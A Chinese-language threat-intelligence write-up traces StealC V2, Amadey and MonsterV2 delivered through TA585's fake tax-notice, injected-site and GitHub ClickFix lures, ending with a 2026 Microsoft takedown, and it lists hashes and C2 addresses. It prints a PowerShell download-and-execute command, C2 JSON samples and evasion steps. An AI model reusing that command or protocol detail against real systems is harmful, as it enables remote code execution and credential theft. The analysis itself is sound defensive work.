# [事件] StealC_v2经Amadey与假税务ClickFix窃密及微软联合查封

* **攻击类型**：ClickFix 命令诱导（假税务/政府通知、被黑网页假验证、GitHub 伪造安全通告）投递多阶段加载器与信息窃取木马
* **活跃时间与地区**：2024–2026 年（Proofpoint 披露 2025 年 2 月起观测到假 IRS/SBA 税务 ClickFix 投递 MonsterV2、2025 年 4–9 月追踪 TA585 Web 注入与 GitHub 诱饵活动；Zscaler 于 2025 年 5 月发布 StealC V2 技术剖析；2026 年 6 月 24 日微软 DCU 发布 StealC 与 Amadey 联合打击行动通报）· 全球及北美财会企业终端（明确规避独联体 CIS 国家语言及俄罗斯、白俄罗斯、乌克兰、哈萨克斯坦等 13 国）· 2025 年 3 月两轮美国 IRS/SBA 主题定向钓鱼各自包含不足 200 封邮件，主要针对财务与会计事务所
* **涉事软件与样本**：
  * **核心窃密家族**：`StealC V2`（含 v2.0.1、v2.1.1、v2.1.3、v2.2.0、v2.2.4 等构建模板，x64 架构，支持 Chrome v20 App-Bound Encryption 绕过与全功能统一文件抓取）
  * **前置投递与伴随家族**：`Amadey`、`MonsterV2`（C++ 客户端 / Go+TypeScript 面板，集 RAT、Stealer、Loader、HVNC 与 Clipper 于一体，标准版 800 美元/月、企业版 2,000 美元/月，多次落地投放同一 C2 下的 `StealC V2` 与 `Remcos RAT`）、`Lumma Stealer`、`Rhadamanthys`
  * **加壳与混淆工具**：`Themida`（StealC V2）、`SonicCrypt`（C++ 加密壳，写盘伪装名 `WinHealth[.]exe` 或 `WindowsSecurity[.]exe` 并经 `CLSID_TaskScheduler` 计划任务启动）
  * **威胁集群与基础设施**：`TA585`（CoreSecThree 集群，使用 Cloudflare 托管域名如 `intlspring[.]com`，通过 `api[.]ipify[.]org` 检测出口 IP）
  * **已知样本哈希与 C2（SHA-256，Proofpoint 2025-10 披露 MonsterV2 / TA585 关联样本）**：
    * `ccac0311b3e3674282d87db9fb8a151c7b11405662159a46dda71039f2200a67` → C2 `139.180.160[.]173:7712`（2025-02-22）
    * `666944b19c707afaa05453909d395f979a267b28ff43d90d143cd36f6b74b53e` → C2 `155.138.150[.]12:7712`（2025-03-08）
    * `7cd1fd7f526d4f85771e3b44f5be064b24fbb1e304148bbac72f95114a13d8c5` → C2 `83.217.208[.]77:7712`（2025-05-12）
    * `0e83e8bfa61400e2b544190400152a54d3544bf31cfec9dda21954a79cf581e9` → C2 `83.217.208[.]77:7712`（2025-05-19）
    * `d221bf1318b8c768a6d824e79c9e87b488c1ae632b33848b638e6b2d4c76182b` → C2 `91.200.14[.]69:7712`（2025-05-26）
    * `69e9c41b5ef6c33b5caff67ffd3ad0ddd01a799f7cde2b182df3326417dfb78e` → C2 `212.102.255[.]102:7712`（2025-06-02）
    * `6237f91240abdbe610a8201c9d55a565aabd2419ecbeb3cd4fe387982369f4ae` → C2 `84.200.154[.]105:7712`（2025-06-09）
    * `b36aac2ea25afd2010d987de524f9fc096bd3e1b723d615a2d85d20c52d2a711` → C2 `144.172.117[.]158:7712`（2025-06-16）
    * `912ef177e319b5010a709a1c7143f854e5d1220d176bc130c5564f5efe8145ed` → C2 `109.120.137[.]128:7712`（2025-06-23）
    * `ba72e8024c90aeffbd56cdf2ab9033a323b63c83bd5df19268978cded466214e` → C2 `84.200.17[.]240:7712`（2025-06-30）
    * `e7bcd70f0ee4a093461cfb964955200b409dfffd3494b692d54618d277cb309e` → C2 `84.200.77[.]213:7712`（2025-07-15）
    * `399d3e0771b939065c980a5e680eec6912929b64179bf4c36cefb81d77a652da` → C2 `79.133.51[.]100:7712`（2025-09-01）
    * `98f647eada829bad4d30594496953ddc788c06044f949514e43c3532a83f79e2`（2025-04-14，TA585 Evasion）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：假税务通告、被黑网站注入与 GitHub 伪造通知引流

* **行为序列与强迫交互**：
  1. **假政府/税务主题邮件与 PDF 跳板（2025 年 2–3 月）**：攻击者向美国财务及会计事务所发送仿冒美国国税局（IRS）及小企业管理局（SBA）的钓鱼邮件（每波少于 200 封）。邮件内附 URL 指向一个在浏览器中直接打开的 PDF 文件，该 PDF 进一步引导点击跳转至部署了 ClickFix 诱导脚本的落地页。
  2. **被入侵合法网站 JavaScript 注入（TA585 / CoreSecThree，2025 年 4–9 月）**：TA585 入侵合法企业网站并注入恶意 JavaScript（例如经由 `intlspring[.]com` 加载），在访客浏览正常网页时直接覆写页面呈现全屏 ClickFix 假人机验证遮罩，且由 TA585 自建后台规则严格过滤爬虫与沙箱流量。
  3. **GitHub 通知滥用与恶意广告（2025 年 8 月）**：TA585 在自控 GitHub 仓库中创建包含伪造安全警告的 Issue 并 `@` 提及大量真实 GitHub 开发者账号，借由 GitHub 官方系统自动发出通知邮件，邮件中的短链接将目标导流至攻击者控制的过滤域名，再跳转至仿冒 GitHub 品牌风格的假 CAPTCHA 验证页。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * **假税务/政府通知（Proofpoint 报告转述）**：钓鱼邮件与内嵌 PDF 冒充美国国税局（IRS）与美国小企业管理局（SBA）官方文书，诱导财务及会计人员点开跳转网页并完成后续校验操作（原报告以网页截图形式展示，正文未逐字转写页面文本）。
> * **伪造 GitHub 安全警告（Proofpoint 报告转述）**：攻击者在 GitHub Issue 中编造虚假安全告警并提及合法账号，触发含短链接的官方通知邮件引诱受害者点击核查。

#### 阶段 2：ClickFix 假 CAPTCHA 阻塞页面与客户端 IP 联动校验

* **行为序列与强迫交互**：
  1. 受害者进入 ClickFix 伪装落地页或被覆盖的合法网站后，页面呈现仿冒人机验证（Fake CAPTCHA）界面，要求用户点击 `"Verify you are human"` 按钮。
  2. 点击验证后，页面弹出详细操作引导，诱使受害者按下 `Win + R` 打开 Windows「运行」对话框（或打开 PowerShell 终端），并将已自动写入剪贴板的恶意 PowerShell 命令粘贴回车执行。
  3. 在 TA585 的 CoreSecThree 变体中，诱骗网页同时在后台高频向诱饵服务端发起心跳轮询（beaconing）。在本地恶意 PowerShell 尚未下载运行并由同一出口 IP 向载荷服务器报到之前，服务端持续返回 `"Access denied"`；一旦服务端确认同一受害者 IP 的恶意载荷已完成回连校验，浏览器页面立即自动解除遮罩并重定向回原始合法网站（URL 附带 `/?verified=true` 参数），制造「人机验证已顺利通过」的逼真闭环体验。
* **真实诱骗原话 / 界面文案**：

> **【ClickFix 假验证按钮与系统按键诱导】**
> * `"Verify you are human"`（验证您是人类）
> * `"Win+R"`（诱导用户按下 Windows 运行快捷键执行粘贴指令）
>
> **【原文转述话术】**
> * 落地页引导访客手工复制并运行恶意 PowerShell 脚本至 Windows 运行框或 PowerShell 终端（"lures visitors to manually run a malicious command in the Windows Run-box or PowerShell terminal"），在后台检测到同 IP 载荷回连后，页面方跳转至附带 `/?verified=true` 的正常页面。

#### 阶段 3：多级 PowerShell / 加载器（Amadey、MonsterV2）落地与反分析逃逸

* **行为序列与强迫交互**：
  1. 受害者粘贴执行第一阶段 PowerShell 命令后，脚本在后台拉取并运行第二阶段 PowerShell 或前置加载器（如 `Amadey`、或经 `SonicCrypt` 加壳保护的 `MonsterV2`）。
  2. 在 `SonicCrypt` 保护链中，加载器首先检查主机内存容量（RAM）及 BIOS 制造商/版本字符串（如核验是否为 `GenuineIntel` 或 `AuthenticAMD`），并根据配置尝试将释放目录添加至 Windows Defender 排除列表。
  3. 通过环境检查后，加载器将解密后的主体以正常系统工具命名（如 `WinHealth[.]exe` 或 `WindowsSecurity[.]exe`）写入磁盘，并通过 Windows 任务计划程序 COM 对象（`CLSID_TaskScheduler`）创建计划任务隐蔽启动，随后进一步以 StealC V2 作为下一阶段载荷注入或下载执行（亦存在 MonsterV2 与其投放的 StealC V2 共用同一 C2 服务器的情况）。
  4. **StealC V2 多格式执行器机制**：StealC V2 自身亦充当加载器，根据 C2 首包配置可在窃密前或窃密后通过 `ShellExecuteEx`（最多重试 10 次）运行 `.exe`、通过 `msiexec.exe /passive`（最多重试 10 次）静默安装 `.msi`，或通过 `powershell.exe -nop -c iex(New-Object Net.WebClient).DownloadString('[payload]')` 无文件执行远程 PowerShell 脚本。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（此阶段已进入后台 PowerShell 与加载器静默执行流程，无面向用户的欺骗界面）。

#### 阶段 4：StealC V2 全量凭证收割、加密回传与 2026 年微软 DCU 打击

* **行为序列与强迫交互**：
  1. `StealC V2` 启动后先核验硬编码过期时间、防多开互斥体及系统语言（若为独联体 CIS 国家语言则直接退出），随后对 C2 地址及 `kernel32.dll`、`crypt32.dll`、`winhttp.dll` 等 14 个系统 DLL 的敏感 API 进行二阶段 RC4 解密。
  2. 恶意软件向 C2 的 HTTP 80 端口发送 JSON 格式 `create` 注册包（携带由系统盘卷序列号生成的 32 位十六进制 UUIDv4 格式 `hwid` 与 `build` 标识），获取 `access_token` 及控制面板下发的采集策略。
  3. 窃密模块提取受害者主机浏览器保存的登录凭据、Cookie（含支持绕过 Chrome v20 App-Bound Encryption 机制）、表单记录、加密货币钱包与浏览器插件数据、Steam 与 Outlook 硬编码路径数据、多显示器桌面截图及通用文件抓取列表，并通过 `upload_file` 操作（含 RC4 加密与每次响应附带 10–15 位十六进制随机字段防静态特征识别）回传至 C2；操作员还可在后台配置规则（如匹配窃取数据中含 `coinbase.com` 的 `marker`），自动触发二次载荷投递并在 Telegram 机器人接收告警。
  4. 任务完成后若配置启用 `self_delete: 1`，StealC V2 执行自删除擦除痕迹；同时微软数字犯罪打击部门（DCU）于 2026 年 6 月 24 日披露针对 StealC 与 Amadey 犯罪基础设施的联合分析与查封行动，阻断其部分核心分发与控制链路。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（此阶段为全后台凭据窃取、C2 加密回传及执法查封事件）。

---

### 真实样本静态逆向与代码对抗特征

1. **StealC V2（v2.0.1–v2.2.4）两阶段 RC4 解密、C2 JSON 协议与版本演进（Zscaler ThreatLabz 披露）**：
   * 样本普遍使用商业保护壳 `Themida` 加壳，所有执行期字符串经 Base64 编码与硬编码 RC4 密钥加密，第二阶段再解密 C2 主机/路径及 `kernel32.dll`、`advapi32.dll`、`crypt32.dll`、`winhttp.dll`、`nss3.dll` 等 14 个 DLL 的动态 API 名称。
   * **C2 协议核心请求与响应结构（HTTP 80 端口，v2.1.1/v2.2.0 起启用 RC4 通信加密并附带随机 10–15 位十六进制键防特征匹配）**：
   ```json
   {
     "build": "main1",
     "hwid": "A9CAA24C-E7F3-3B20-0F54-4BE8A7DC2330",
     "type": "create"
   }
   ```
   ```json
   {
     "8b31887be2030b7": "c689cbd9ecfa3cc",
     "opcode": "success",
     "access_token": "f066fcda843438[..]f666733c11901ae74102df",
     "self_delete": 1,
     "take_screenshot": 1,
     "loader": 0,
     "steal_steam": 0,
     "steal_outlook": 1,
     "browsers": [],
     "plugins": [],
     "files": []
   }
   ```
   * **控制端更新机制（`version.json`）与子载荷执行指令**：
   ```json
   {
     "version": "2.2.4",
     "admin_update": true,
     "gate_update": true,
     "db_update": false,
     "changes": [
       {"type": "gate", "description": "Fix build block requests v2"}
     ]
   }
   ```
   * 远程 PowerShell 加载指令：`powershell.exe -nop -c iex(New-Object Net.WebClient).DownloadString('[payload]')`；MSI 静默安装参数：`msiexec.exe /passive`。

2. **MonsterV2 与 SonicCrypt 对抗特征（Proofpoint 披露）**：
   * **API 加密与互斥体**：采用 LibSodium 生态的 ChaCha20 算法（内存可见常量 `"expand 32-byte k"`）配合每样本 32 字节头密钥材料 + 主密钥派生密钥，对配置块先 ChaCha20 解密再经嵌入式 ZLib（`78 9C` 头）解压；高危权限请求包含 `SeDebugPrivilege`、`SeTakeOwnershipPrivilege`、`SeSecurityPrivilege`、`SeShutdownPrivilege` 等；互斥体格式固定为 `Mutant-<64位十六进制字符>`（如 `Mutant-5B7C3E6F9D8A1F42BCDE0347FA8C9E12D13A4597628F6BD57C4E81A9670D3F5A`）。
   * **网络通信**：连接 C2（TCP 7712 端口）前先请求 `api[.]ipify[.]org` 获取外网 IP 与地域；C2 响应可故意填充至数 MB 大小干扰检测，解包采用 Base64 + ChaCha20 + ZLib 还原为类 JSON 指令结构。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Microsoft Security Blog: StealC and Amadey — Breaking Down Infostealers & Disruption (2026-06-24)](https://www.microsoft.com/en-us/security/blog/2026/06/24/stealc-and-amadey-breaking-down-infostealers-and-the-cybercrime-services-that-deliver-them)
  * [Zscaler ThreatLabz: I StealC You — Tracking Rapid Changes to StealC](https://www.zscaler.com/jp/blogs/security-research/i-stealc-you-tracking-rapid-changes-stealc)
  * [Proofpoint: When the Monster Bytes — Tracking TA585 & StealC Arsenal](https://www.proofpoint.com/us/blog/threat-insight/when-monster-bytes-tracking-ta585-and-its-arsenal)
